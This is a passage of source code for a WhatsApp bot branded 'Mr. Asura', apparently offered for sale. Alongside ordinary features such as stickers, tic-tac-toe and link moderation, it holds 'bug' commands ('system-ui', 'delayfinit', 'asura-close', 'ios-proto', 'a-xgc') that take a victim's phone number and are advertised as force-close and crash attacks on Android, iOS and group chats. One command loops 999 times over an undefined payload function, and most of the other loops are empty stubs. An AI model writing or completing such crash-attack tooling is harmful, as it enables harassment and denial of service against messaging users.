        axios.get('http://qaz.wtf/u/convert.cgi?text='+teks)
        .then(({ data }) => {
            let $ = cheerio.load(data)
            let hasil = []
            $('table > tbody > tr').each(function (a, b) {
hasil.push({ name: $(b).find('td:nth-child(1) > span').text(), result: $(b).find('td:nth-child(2)').text().trim() })
            })
            resolve(hasil)
        })
    })
}
async function styletexts(teks) {
    return new Promise((resolve, reject) => {
        axios.get('http://qaz.wtf/u/convert.cgi?text='+teks)
        .then(({ data }) => {
            let $ = cheerio.load(data)
            let hasil = []
            $('table > tbody > tr').each(function (a, b) {
hasil.push({ name: $(b).find('td:nth-child(1) > span').text(), result: $(b).find('td:nth-child(2)').text().trim() })
            })
            resolve(hasil)
        })
    })
}
function getRandomFile(ext) {
    return `${Math.floor(Math.random() * 10000)}${ext}`;
}
async function makeStickerFromUrl(imageUrl, demmy, m) {
    try {
        let buffer;
        if (imageUrl.startsWith("data:")) {
            const base64Data = imageUrl.split(",")[1];
            buffer = Buffer.from(base64Data, 'base64');
        } else {
            const response = await axios.get(imageUrl, { responseType: 'arraybuffer' });
            buffer = Buffer.from(response.data, "binary");
        }
        
        const webpBuffer = await sharp(buffer)
            .resize(512, 512, { fit: 'contain', background: { r: 255, g: 255, b: 255, alpha: 0 } })
            .webp({ quality: 70 })
            .toBuffer();
        
        const penis = await addExif(webpBuffer, global.packname, global.author)

        const fileName = getRandomFile(".webp");
        fs.writeFileSync(fileName, webpBuffer);

        await asura.sendMessage(m.chat, {
            sticker: penis,
            contextInfo: {
                externalAdReply: {
                    showAdAttribution: true,
                    title: `𝙱𝚛𝚘𝚔𝚎𝚗𝚜 𝚜𝚑𝚛𝚒𝚗𝚎`,
                    body: `𝙼𝚁.𝙰𝚂𝚄𝚁𝙰`,
                    mediaType: 3,
                    renderLargerThumbnail: false,
                    thumbnailUrl: ThumbUrl, 
                    sourceUrl: `t.me/Lordbroken_solos`
                }
            }
        }, { quoted: m });

        fs.unlinkSync(fileName);
    } catch (error) {
        console.error("Error creating sticker:", error);
        m.reply(' check console.');
    }
}
async function doneress () {
if (!q) throw "𝙳𝙾𝙽𝙴 𝚁𝙴𝚂𝙿𝙾𝙽𝚂𝙴"
let pepec = q.replace(/[^0-9]/g, "")
let ressdone = `🎯
[ ꪉ ] done : _*${command}*_❕`

  let buttons = [
        { buttonId: ".xmenu", buttonText: { displayText: "𝙱𝙰𝙲𝙺 𝚃𝙾 𝙼𝙴𝙽𝚄" } }, 
         { buttonId: ".sc", buttonText: { displayText: "𝙶𝙴𝚃 𝚂𝙲𝚁𝙸𝙿𝚃" } }
    ];

    let buttonMessage = {
        image: thumb, 
        caption: ressdone,
        contextInfo: {
            forwardingScore: 999,
            isForwarded: true,
            forwardedNewsletterMessageInfo: {
                newsletterJid: "120363331859075083@newsletter",
                newsletterName: "ℓσя∂ вяσкєи"
            }
        },
        footer: "© 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚟2",
        buttons: buttons,
        viewOnce: true,
        headerType: 6
    };
await asura.sendMessage(m.chat, buttonMessage, { quoted: cursor });
}
async function ephoto(url, texk) {
let form = new FormData 
let gT = await axios.get(url, {
  headers: {
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36"
  }
})
let $ = cheerio.load(gT.data)
let text = texk
let token = $("input[name=token]").val()
let build_server = $("input[name=build_server]").val()
let build_server_id = $("input[name=build_server_id]").val()
form.append("text[]", text)
form.append("token", token)
form.append("build_server", build_server)
form.append("build_server_id", build_server_id)
let res = await axios({
  url: url,
  method: "POST",
  data: form,
  headers: {
    Accept: "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
    cookie: gT.headers["set-cookie"]?.join("; "),
    ...form.getHeaders()
  }
})
let $$ = cheerio.load(res.data)
let json = JSON.parse($$("input[name=form_value_input]").val())
json["text[]"] = json.text
delete json.text
let { data } = await axios.post("https://en.ephoto360.com/effect/create-image", new URLSearchParams(json), {
  headers: {
    "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
    cookie: gT.headers["set-cookie"].join("; ")
    }
})
return build_server + data.image
}

  //game
        this.game = this.game ? this.game : {}
        let room = Object.values(this.game).find(room => room.id && room.game && room.state && room.id.startsWith('tictactoe') && [room.game.playerX, room.game.playerO].includes(m.sender) && room.state == 'PLAYING')
        if (room) {
            let ok
            let isWin = !1
            let isTie = !1
            let isSurrender = !1
            // reply(`[DEBUG]\n${parseInt(m.text)}`)
            if (!/^([1-9]|(me)?giveup|surr?ender|off|skip)$/i.test(m.text)) return
            isSurrender = !/^[1-9]$/.test(m.text)
            if (m.sender !== room.game.currentTurn) {
                if (!isSurrender) return !0
            }
            if (!isSurrender && 1 > (ok = room.game.turn(m.sender === room.game.playerO, parseInt(m.text) - 1))) {
                reply({
                    '-3': 'The game is over',
                    '-2': 'Invalid',
                    '-1': 'Invalid Position',
                    0: 'Invalid Position',
                } [ok])
                return !0
            }
            if (m.sender === room.game.winner) isWin = true
            else if (room.game.board === 511) isTie = true
            let arr = room.game.render().map(v => {
                return {
                    X: '❌',
                    O: '⭕',
                    1: '1️⃣',
                    2: '2️⃣',
                    3: '3️⃣',
                    4: '4️⃣',
                    5: '5️⃣',
                    6: '6️⃣',
                    7: '7️⃣',
                    8: '8️⃣',
                    9: '9️⃣',
                } [v]
            })
            if (isSurrender) {
                room.game._currentTurn = m.sender === room.game.playerX
                isWin = true
            }
            let winner = isSurrender ? room.game.currentTurn : room.game.winner
            let str = `Room ID: ${room.id}

${arr.slice(0, 3).join('')}
${arr.slice(3, 6).join('')}
${arr.slice(6).join('')}

${isWin ? `@${winner.split('@')[0]} Won!` : isTie ? `Game over` : `Turn ${['❌', '⭕'][1 * room.game._currentTurn]} (@${room.game.currentTurn.split('@')[0]})`}
❌: @${room.game.playerX.split('@')[0]}
⭕: @${room.game.playerO.split('@')[0]}

Type *surrender* to surrender and admit defeat`
            if ((room.game._currentTurn ^ isSurrender ? room.x : room.o) !== m.chat)
                room[room.game._currentTurn ^ isSurrender ? 'x' : 'o'] = m.chat
            if (room.x !== room.o) asura.sendText(room.x, str, m, {
                mentions: parseMention(str)
            })
            asura.sendText(room.o, str, m, {
                mentions: parseMention(str)
            })
            if (isTie || isWin) {
                delete this.game[room.id]
            }
        }
        
// end

if (m.isGroup && global._antilink[m.chat]) {
    const detectLink = /(https?:\/\/[^\s]+)|(\b\S*\.com\S*\b)/gi;
    const msgText = m.text || m.body || '';
    if (detectLink.test(msgText) && !isAdmins && !m.key.fromMe) {
        await asura.sendMessage(m.chat, { delete: m.key });
    }
}
// PRIVATE MODE CHECK
if (!global.isPublic && !isCreator) {
    return; // block others
}
/// kick func 

if (m.isGroup) {
    groupMetadata = await asura.groupMetadata(m.chat);
    participants = groupMetadata.participants;

    isAdmins = participants.some(
        u => u.id === m.sender && (u.admin === "admin" || u.admin === "superadmin")
    );

    isBotAdmins = participants.some(
        u => u.id === asura.user.id && (u.admin === "admin" || u.admin === "superadmin")
    );
}
///bug func end

switch(command) {
case 'asura': 
case 'menu': {
if (isban) return reply(' banned from accessing');
let caption = ` 
\`ℓσя∂ вяσкєи ѕσℓσ'ѕ\`
┌─[ ⟟⟟ ]───────[ ⟟⟟ ]─┐
 ⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈┈⋆
 > 𝙳𝙴𝚅   : ℓσя∂ вяσкєи
 > 𝚄𝚂𝙴𝚁  : ${m.pushName}
 > 𝙿𝚁𝙴𝙵𝙸𝚇 : [ ${prefix} ]
 ⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆
└─[ ⟟⟟ ]───────[ ⟟⟟ ]─┘
   
      ♥︎「 𝙰𝙻𝙻 𝙼𝙴𝙽𝚄 」♥︎
      
[ ⟟⟟ ] *⟢𝙰𝙽𝙳𝚁𝙾 𝙺𝙸𝙻𝙻𝙴𝚁_*
[ ⟟⟟ ] *⟢𝙸𝙾𝚂 𝙺𝙸𝙻𝙻𝙴𝚁_*
[ ⟟⟟ ] *⟢𝙶𝚁𝙾𝚄𝙿 𝙺𝙸𝙻𝙻𝙴𝚁_*
[ ⟟⟟ ] *⟢𝙱𝚄𝚈 𝚂𝙲_*
`
const buttons = [
    {
      buttonId: "singleSelect",
      buttonText: { displayText: "𝙰𝚂𝚄𝚁𝙰 𝙱𝚄𝙶𝚂" },
      type: 4,
      nativeFlowInfo: {
        name: "single_select",
        paramsJson: JSON.stringify({
          title: "𝙱𝚄𝙶 𝙼𝙴𝙽𝚄",
          sections: [
            {
              title: "𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 [ ⟟⟟ ]",
              rows: [
                {
                  title: "𝙸𝙾𝚂 𝙱𝚄𝙶𝚂",
                  description: "ℓσя∂ вяσкєи",
                  id: ".ios_bugs"
                },
                {
                  title: "𝙰𝙽𝙳𝚁𝙾 𝙱𝚄𝙶𝚂",
                  description: "ℓσя∂ вяσкєи",
                  id: ".android_bugs"
                }
              ]
            }
          ]
        })
      }
    }
  ];

  await asura.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/zd1y4h.jpeg" },
    caption,
    mentions: [m.sender],
    footer: "𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊",
    buttons,
    viewOnce: true,
    headerType: 6,
    quoted: m,
    contextInfo: {
      isForwarded: true,
      forwardingScore: 99999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: `120363421188610780@newsletter`,
        newsletterName: `𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊`
      }
    }
  });
  await asura.sendMessage(m.chat, {

audio: asuraplay,

mimetype: 'audio/mpeg'

}, { quoted: m})  
}
break;
case 'android_bugs': case "android_bugs": {
if (isban) return reply(' banned from accessing');
    await reaction(m.chat, "🌹");
    
    const caption = `
┌─[ ⟟⟟ ]───────[ ⟟⟟ ]─┐
 ⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈┈⋆
 > 𝙳𝙴𝚅   : ℓσя∂ вяσкєи
 > 𝚄𝚂𝙴𝚁  : ${m.pushName}
 > 𝙿𝚁𝙴𝙵𝙸𝚇 : [ ${prefix} ]
 ⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆
└─[ ⟟⟟ ]───────[ ⟟⟟ ]─┘

 ☆『𝙰𝙽𝙳𝚁𝙾 𝙺𝙸𝙻𝙻 𝙼𝙴𝙽𝚄』☆
┌─⟟⟟─────────────⟟⟟─┐
✦ ╔═ ❖ asura-close 234xxx
✦ ╚➺ ғᴏʀᴄᴇᴄʟᴏsᴇ
✦
✦ ╔═ ❖ delayfinit 234xxx
✦ ╚➺ ᴅᴇʟᴀʏ ɪɴᴠɪs
✦
✦ ╔═ ❖ system-ui 234xxx
✦ ╚➺ ʙʟᴀɴᴋ x ᴛᴀᴘ ᴄʀᴀsʜ
✦
✦ ╔═ ❖ suracombo 234xxx
✦ ╚➺ ғᴄɪɴᴠɪ x ᴅᴇʟᴀʏɪɴᴠɪ
└─⟟⟟─────────────⟟⟟─┘
`
const buttons = [
    {
      buttonId: ".groupmenu",
      buttonText: { displayText: "𝙾𝚃𝙷𝙴𝚁 𝙼𝙴𝙽𝚄" },
      type: 1
    },
    {
      buttonId: ".menu2",
      buttonText: { displayText: "𝙶𝙴𝚃 𝚂𝙲" },
      type: 1
    },
  ];

  await asura.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/zd1y4h.jpeg" },
    caption,
    mentions: [m.sender],
    footer: "𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊",
    buttons,
    viewOnce: true,
    headerType: 6,
    quoted: m,
    contextInfo: {
      isForwarded: true,
      forwardingScore: 99999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: `120363421188610780@newsletter`,
        newsletterName: `𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖊𝖎𝖓𝖊`
      }
    }
  });
  await asura.sendMessage(m.chat, {

audio: asuraplay,

mimetype: 'audio/mpeg'

}, { quoted: m})  
}
break;
case 'ios_bugs': case "ios_bugs": {
if (isban) return reply(' banned from accessing');
    await reaction(m.chat, "🌹");
    
    const caption = `
┌─[ ⟟⟟ ]───────[ ⟟⟟ ]─┐
 ⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈┈⋆
 > 𝙳𝙴𝚅   : ℓσя∂ вяσкєи
 > 𝚄𝚂𝙴𝚁  : ${m.pushName}
 > 𝙿𝚁𝙴𝙵𝙸𝚇 : [ ${prefix} ]
 ⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆
└─[ ⟟⟟ ]───────[ ⟟⟟ ]─┘

  ☆『𝙸𝙾𝚂 𝙺𝙸𝙻𝙻 𝙼𝙴𝙽𝚄』☆
┌─⟟⟟─────────────⟟⟟─┐
✦ ╔═ ❖ 𝙸𝙾𝚂-𝙲𝙻𝙾𝚂𝙴 234xxx
✦ ╚➺ ForceClose iOS
✦
✦ ╔═ ❖ 𝙸𝙾𝚂-𝙿𝚁𝙾𝚃𝙾 234xxx
✦ ╚➺ Delay x FC iOS
└─⟟⟟─────────────⟟⟟─┘
`
const buttons = [
    {
      buttonId: ".groupmenu",
      buttonText: { displayText: "𝙾𝚃𝙷𝙴𝚁 𝙼𝙴𝙽𝚄" },
      type: 1
    },
    {
      buttonId: ".menu2",
      buttonText: { displayText: "𝙶𝙴𝚃 𝚂𝙲" },
      type: 1
    },
  ];

  await asura.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/zd1y4h.jpeg" },
    caption,
    mentions: [m.sender],
    footer: "𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊",
    buttons,
    viewOnce: true,
    headerType: 6,
    quoted: m,
    contextInfo: {
      isForwarded: true,
      forwardingScore: 99999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: `120363421188610780@newsletter`,
        newsletterName: `𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊`
      }
    }
  });
  await asura.sendMessage(m.chat, {

audio: asuraplay,

mimetype: 'audio/mpeg'

}, { quoted: m})  
}
break;
case 'groupmenu': case "group": {
if (isban) return reply(' banned from accessing');
    await reaction(m.chat, "🕸️");
    
    const caption = `
┌─[ ⟟⟟ ]───────[ ⟟⟟ ]─┐
 ⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈┈⋆
 > 𝙳𝙴𝚅   : ℓσя∂ вяσкєи
 > 𝚄𝚂𝙴𝚁  : ${m.pushName}
 > 𝙿𝚁𝙴𝙵𝙸𝚇 : [ ${prefix} ]
 ⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆
└─[ ⟟⟟ ]───────[ ⟟⟟ ]─┘

┏━━━『 𝙶𝚁𝙾𝚄𝙿 𝙼𝙴𝙽𝚄 』
┃⟢clearbug 
┃⟢owner
┃⟢sticker
⋆╔═ ❖ 𝙰-𝚇𝙶𝙲 [𝙻𝙸𝙽𝙺]
⋆╚➺ Group bug
┃⟢credits
┃⟢kick
┃⟢tagall
┗━━━━━━━━
`
const buttons = [
    {
      buttonId: ".android_bugs",
      buttonText: { displayText: "𝙰𝙽𝙳𝚁𝙾 𝙱𝚄𝙶𝚂" },
      type: 1
    },
    {
      buttonId: ".menu2",
      buttonText: { displayText: "𝙶𝙴𝚃 𝚂𝙲" },
      type: 1
    },
  ];

  await asura.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/zd1y4h.jpeg" },
    caption,
    mentions: [m.sender],
    footer: "𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊",
    buttons,
    viewOnce: true,
    headerType: 6,
    quoted: m,
    contextInfo: {
      isForwarded: true,
      forwardingScore: 99999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: `120363421188610780@newsletter`,
        newsletterName: `𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊`
      }
    }
  });
  await asura.sendMessage(m.chat, {

audio: asuraplay,

mimetype: 'audio/mpeg'

}, { quoted: m})  
}
break;
case 'menu2': case "menu2": {
if (isban) return reply(' banned from accessing');
    await reaction(m.chat, "🥰");
    
    const caption = `
┌─[ ⟟⟟ ]───────[ ⟟⟟ ]─┐
 ⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈┈⋆
 > 𝙳𝙴𝚅   : ℓσя∂ вяσкєи
 > 𝚄𝚂𝙴𝚁  : ${m.pushName}
 > 𝙿𝚁𝙴𝙵𝙸𝚇 : [ ${prefix} ]
 ⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆
└─[ ⟟⟟ ]───────[ ⟟⟟ ]─┘

┏━━━『 𝙼𝙴𝙽𝚄 2 』
┃⟢addprem
┃⟢delprem
┃⟢addowner
┃⟢delowner
┃⟢public
┃⟢private
┃⟢ping
┃⟢runtime
┃⟢scripts
┗━━━━━━━━

      『𝙶𝙴𝚃 𝚂𝙲』
> 𝚃𝙾 𝙶𝙴𝚃 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚂𝙲
> 𝙼𝙴𝚂𝚂𝙰𝙶𝙴 𝙾𝚆𝙽𝙴𝚁 
> t.me/Lordbroken_solo's
> https://wa.me/2348080949429

> ᴘᴏᴡᴇʀᴇᴅ ʙʏ ℓσя∂ вяσкєи`
const buttons = [
    {
      buttonId: ".ios_bugs",
      buttonText: { displayText: "𝙸𝙾𝚂 𝙱𝚄𝙶𝚂" },
      type: 1
    },
      ];

  await asura.sendMessage(m.chat, {
    image: { url: "https://files.catbox.moe/zd1y4h.jpeg" },
    caption,
    mentions: [m.sender],
    footer: "𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊",
    buttons,
    viewOnce: true,
    headerType: 6,
    quoted: m,
    contextInfo: {
      isForwarded: true,
      forwardingScore: 99999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: `120363421188610780@newsletter`,
        newsletterName: `𝕭𝖗𝖔𝖐𝖊𝖓𝖘 𝖘𝖍𝖗𝖎𝖓𝖊`
      }
    }
  });
  await asura.sendMessage(m.chat, {

audio: asuraplay,

mimetype: 'audio/mpeg'

}, { quoted: m})  
}
break;
// END OF CASE MENU
// Coded By Gentle
case 'system-ui': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }

  let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:
`⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url:` https://wa.me/${targetNumber}` } }
    ]
  }, { quoted: m })

  await sleep(1500)

  try {
    for (let i = 0; i < 100; i++) {
      await sleep(3000)
    }

    await asura.sendMessage(m.chat, {
      text:` 𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝙲𝙴𝚂𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
  
case 'delayfinit': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }

let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:`
⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url: `https://wa.me/${targetNumber}` }}
    ]
  }, { quoted: m })

  await sleep(1500)
  try {
  
      for (let i = 0; i < 999; i++) {
    await Kentot(asura, target);
    await sleep(3000);
    }
    // Success Message (quotes original command, no photo, no buttons)
    await asura.sendMessage(m.chat, {
      text: `
𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝚂𝙴𝚇𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
 
case 'asura-close': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }
let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:`
⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url: `https://wa.me/${targetNumber}` }}
    ]
  }, { quoted: m })

  await sleep(1500)
  try {
  
      for (let i = 0; i < 50; i++) {
    }
    // Success Message (quotes original command, no photo, no buttons)
    await asura.sendMessage(m.chat, {
      text: `
𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝚂𝙴𝚇𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
case 'sura-combo': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }

let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:`
⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url: `https://wa.me/${targetNumber}` }}
    ]
  }, { quoted: m })

  await sleep(1500)
  try {
  
      for (let i = 0; i < 50; i++) {
    await sleep(3000);
    }
    // Success Message (quotes original command, no photo, no buttons)
    await asura.sendMessage(m.chat, {
      text: `
𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝚂𝙴𝚇𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
// IOS 
case 'ios-close': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }

let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:`
⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url: `https://wa.me/${targetNumber}` }}
    ]
  }, { quoted: m })

  await sleep(1500)
  try {
  
      for (let i = 0; i < 50; i++) {

    await sleep(2000);
    }
    // Success Message (quotes original command, no photo, no buttons)
    await asura.sendMessage(m.chat, {
      text: `
𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝚂𝙴𝚇𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
case 'ios-proto': {
  if (!isCreator) return reply(mess.owner)

  if (!text && !m.quoted && !m.mentionedJid?.[0]) {
    return asura.sendMessage(m.chat, {
      text:` *Usage:*\n${prefix + command} 234xxx`
    }, { quoted: m })
  }

let target = m.mentionedJid[0] ? m.mentionedJid[0] : text.replace(/[^0-9]/g, '') + '@s.whatsapp.net'
  let targetNumber = target.split('@')[0]

  // Processing Message (photo + Check Target button)
  const processing = await asura.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/m8qdvp.jpeg' },
    caption:`
⋆┈┈┈☽ 𝙼𝚁 𝙰𝚂𝚄𝚁𝙰 ☾┈┈⋆
∆ Sending bugs: @${targetNumber}...
∆ cool off 5 mins..
𝑝𝑟𝑜𝑐𝑒𝑠𝑠𝑖𝑛𝑔....
⋆┈┈┈☽ 𝚅𝙴𝚁𝚂𝙸𝙾𝙽 II ☾┈┈⋆`,
    mentions: [target],
    Buttons: [
      { index: 1, urlButton: { displayText: 'Check Target', url: `https://wa.me/${targetNumber}` }}
    ]
  }, { quoted: m })

  await sleep(1500)
  try {
  
      for (let i = 0; i < 50; i++) {

    await sleep(2000);
    }
    // Success Message (quotes original command, no photo, no buttons)
    await asura.sendMessage(m.chat, {
      text: `
𝙱𝚄𝙶𝚂 𝚂𝙴𝙽𝚃 𝚂𝚄𝙲𝚂𝙴𝚇𝙵𝚄𝙻𝙻𝚈🏴‍☠️!`,
      mentions: [target]
    }, { quoted: m })

  } catch (err) {
    await asura.sendMessage(m.chat, {
      text:` Bug failed!\nTarget may be offline or protected.\nError: ${err.message || err}`,
      mentions: [target]
    }, { quoted: processing })
  }

  break
}
//====================[ CASE BUG GROUP ]===========================//
case 'a-xgc': {

    const quotedReply = async (txt) => {
        return asura.sendMessage(m.chat, { 
            text: txt, 
            quoted: m.quoted || m 
        });
    };

    if (!isPremium) return quotedReply("Premium Users Only");
    if (!m.isGroup) return quotedReply("This command can only be used in a group!");

    await quotedReply('ꦽ🧪⃟꙰。⌁𝐌𝐫.𝐀𝐬𝐮𝐫𝐚ꦾꦼꦿ𝐋𝐨𝐫𝐝 𝐁𝐫𝐨𝐤ꦽ꧂ꦾꦼꦿ𝐞𝐧♥☆😈🌹!!!');

    for (let i = 0; i < 100; i++) {       

        await sleep(2000);
    }
}
break;

case 'sticker':
case 's': {

    // Plain text reply helper
    const quotedReply = async (txt) => {
        if (m.quoted) {
